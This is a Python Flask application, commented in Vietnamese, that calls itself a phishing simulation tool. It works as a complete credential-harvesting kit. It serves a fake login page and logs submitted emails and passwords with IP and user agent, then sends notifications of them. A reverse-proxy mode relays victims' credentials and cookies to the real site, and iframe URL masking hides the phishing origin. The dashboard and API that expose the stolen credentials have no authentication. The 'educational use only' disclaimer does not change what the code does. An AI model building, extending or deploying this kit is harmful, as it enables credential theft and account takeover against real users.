#!/usr/bin/env python3
"""
Phishing Simulation Tool - Flask Application
⚠️  CHỈ DÙNG CHO MỤC ĐÍCH GIÁO DỤC VÀ ĐÀO TẠO AN NINH MẠNG ⚠️
"""

import os
import sys
import json
import datetime
import requests
from flask import Flask, render_template, request, redirect, url_for, jsonify, Response
from urllib.parse import urljoin, urlparse

# Import modules
from modules.logger import Logger
from modules.notifier import Notifier
from modules.config import Config

# Khởi tạo Flask app
app = Flask(__name__)
app.config['SECRET_KEY'] = Config.SECRET_KEY

# Khởi tạo các module
logger = Logger()
notifier = Notifier()

# ============================================================
# PROXY HANDLER (URL Masking)
# ============================================================
class ProxyHandler:
    """Xử lý proxy reverse để masking URL"""
    
    def __init__(self):
        self.target_url = Config.REAL_SERVER_URL.rstrip('/')
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
    
    def proxy_request(self, path: str = '', method: str = None, 
                     data: bytes = None, headers: dict = None):
        """Chuyển tiếp request đến server thật"""
        target = f"{self.target_url}/{path.lstrip('/')}"
        
        if method is None:
            method = request.method
        
        if headers is None:
            headers = {k: v for k, v in request.headers 
                      if k.lower() not in ['host', 'content-length']}
        
        if data is None:
            data = request.get_data()
        
        cookies = request.cookies
        
        try:
            resp = self.session.request(
                method=method,
                url=target,
                headers=headers,
                data=data,
                cookies=cookies,
                allow_redirects=False,
                timeout=30
            )
            
            response = Response(
                resp.content,
                status=resp.status_code,
                headers=dict(resp.headers)
            )
            
            for cookie in resp.cookies:
                response.set_cookie(
                    cookie.name,
                    cookie.value,
                    domain=cookie.domain,
                    path=cookie.path,
                    expires=cookie.expires,
                    secure=cookie.secure,
                    httponly=cookie.has_nonstandard_attr('HttpOnly')
                )
            
            return response
            
        except requests.exceptions.RequestException as e:
            logger.log_error(f"Proxy error: {e}")
            return Response(
                f"Proxy error: {str(e)}",
                status=502,
                headers={'Content-Type': 'text/plain'}
            )
    
    def proxy_form_login(self):
        """Xử lý login form qua proxy"""
        try:
            email = request.form.get('email', '').strip()
            password = request.form.get('password', '').strip()
            
            timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            ip_address = request.remote_addr
            user_agent = request.headers.get('User-Agent', 'Unknown')
            
            logger.log_credential(
                email=email,
                password=password,
                ip=ip_address,
                user_agent=user_agent,
                timestamp=timestamp
            )
            
            if Config.ENABLE_NOTIFICATIONS:
                notifier.send_notification(
                    email=email,
                    password=password,
                    ip=ip_address,
                    user_agent=user_agent
                )
            
            return self.proxy_request(
                path='login',
                method='POST',
                data=request.get_data(),
                headers={k: v for k, v in request.headers 
                        if k.lower() not in ['host', 'content-length']}
            )
            
        except Exception as e:
            logger.log_error(f"Proxy login error: {e}")
            return redirect(Config.REDIRECT_URL)

# Khởi tạo proxy
proxy = ProxyHandler()

# ============================================================
# ROUTES
# ============================================================

# Route: Trang chủ (có masking)
@app.route('/', defaults={'path': ''})
@app.route('/<path:path>')
def index(path):
    """Hiển thị trang đăng nhập giả mạo hoặc proxy"""
    if Config.USE_MASKING and not path.startswith(('api/', 'static/', 'dashboard')):
        if not path or path == '':
            return render_template('index.html')
        return proxy.proxy_request(path)
    
    return render_template('index.html')

# Route: Masking - Hiển thị iframe
@app.route('/mask')
def mask():
    """Trang masking - hiển thị iframe với URL thật"""
    real_url = request.args.get('url', Config.REAL_SERVER_URL)
    return render_template('mask.html', real_url=real_url)

# Route: Masking với path cụ thể
@app.route('/mask/<path:path>')
def mask_path(path):
    """Masking với path cụ thể"""
    real_url = f"{Config.REAL_SERVER_URL}/{path}"
    return render_template('mask.html', real_url=real_url)

# Route: Xử lý đăng nhập (có hỗ trợ proxy)
@app.route('/login', methods=['POST'])
def login():
    """Xử lý thông tin đăng nhập"""
    if Config.USE_MASKING and Config.PROXY_LOGIN:
        return proxy.proxy_form_login()
    
    try:
        email = request.form.get('email', '').strip()
        password = request.form.get('password', '').strip()
        remember_me = request.form.get('remember', 'off') == 'on'
        
        timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        ip_address = request.remote_addr
        user_agent = request.headers.get('User-Agent', 'Unknown')
        
        logger.log_credential(
            email=email,
            password=password,
            ip=ip_address,
            user_agent=user_agent,
            timestamp=timestamp
        )
        
        if Config.ENABLE_NOTIFICATIONS:
            notifier.send_notification(
                email=email,
                password=password,
                ip=ip_address,
                user_agent=user_agent
            )
        
        return redirect(Config.REDIRECT_URL)
        
    except Exception as e:
        logger.log_error(f"Login error: {e}")
        return redirect(Config.REDIRECT_URL)

# ============================================================
# ===== DASHBOARD - ĐÃ BỎ XÁC THỰC =====
# ============================================================
@app.route('/dashboard')
def dashboard():
    """
    Dashboard quản lý - KHÔNG CẦN XÁC THỰC
    ⚠️ CHỈ DÙNG CHO MỤC ĐÍCH TEST/GIÁO DỤC
    """
    # Lấy dữ liệu logs
    logs = logger.get_logs(limit=100)
    stats = logger.get_stats()
    
    return render_template(
        'dashboard.html',
        logs=logs,
        stats=stats,
        total=len(logs)
    )

# ============================================================
# API ROUTES (Không cần xác thực)
# ============================================================

@app.route('/api/logs')
def api_logs():
    """API lấy logs dạng JSON"""
    limit = request.args.get('limit', 100, type=int)
    logs = logger.get_logs(limit=limit)
    return jsonify({'logs': logs, 'total': len(logs)})

@app.route('/api/stats')
def api_stats():
    """API lấy thống kê dạng JSON"""
    stats = logger.get_stats()
    return jsonify(stats)

@app.route('/api/clear', methods=['POST'])
def clear_logs():
    """Xóa logs"""
    try:
        logger.clear_logs()
        return jsonify({'success': True, 'message': 'Logs cleared'})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)}), 500

# ============================================================
# ERROR HANDLERS
# ============================================================

@app.errorhandler(404)
def page_not_found(e):
    try:
        return render_template('404.html'), 404
    except:
        return """
        <html>
        <head><title>404 - Not Found</title></head>
        <body style="font-family:Arial;text-align:center;padding:50px;">
            <h1>404 - Không tìm thấy trang</h1>
            <a href="/">← Quay lại</a>
        </body>
        </html>
        """, 404

@app.errorhandler(500)
def internal_server_error(e):
    try:
        return render_template('500.html'), 500
    except:
        return """
        <html>
        <head><title>500 - Server Error</title></head>
        <body style="font-family:Arial;text-align:center;padding:50px;">
            <h1>500 - Lỗi Server</h1>
            <a href="/">← Quay lại</a>
        </body>
        </html>
        """, 500

# ============================================================
# Run application
# ============================================================
if __name__ == '__main__':
    print(f"""
╔══════════════════════════════════════════════════════════════╗
║              PHISHING SIMULATION TOOL                       ║
║                    v{Config.VERSION}                         ║
╚══════════════════════════════════════════════════════════════╝

📋 Thông tin cấu hình:
  - Server: http://{Config.HOST}:{Config.PORT}
  - Dashboard: http://{Config.HOST}:{Config.PORT}/dashboard
  - Debug: {Config.DEBUG}
  - URL Masking: {'✅ Bật' if Config.USE_MASKING else '❌ Tắt'}
  - Proxy Login: {'✅ Bật' if Config.PROXY_LOGIN else '❌ Tắt'}
  - Real Server: {Config.REAL_SERVER_URL}

🔓 Dashboard: KHÔNG CẦN XÁC THỰC (CHỈ DÙNG TEST)

⚠️  WARNING: This tool is for educational purposes only!
   Do not use for illegal activities.
""")
    
    app.run(
        host=Config.HOST,
        port=Config.PORT,
        debug=Config.DEBUG
    )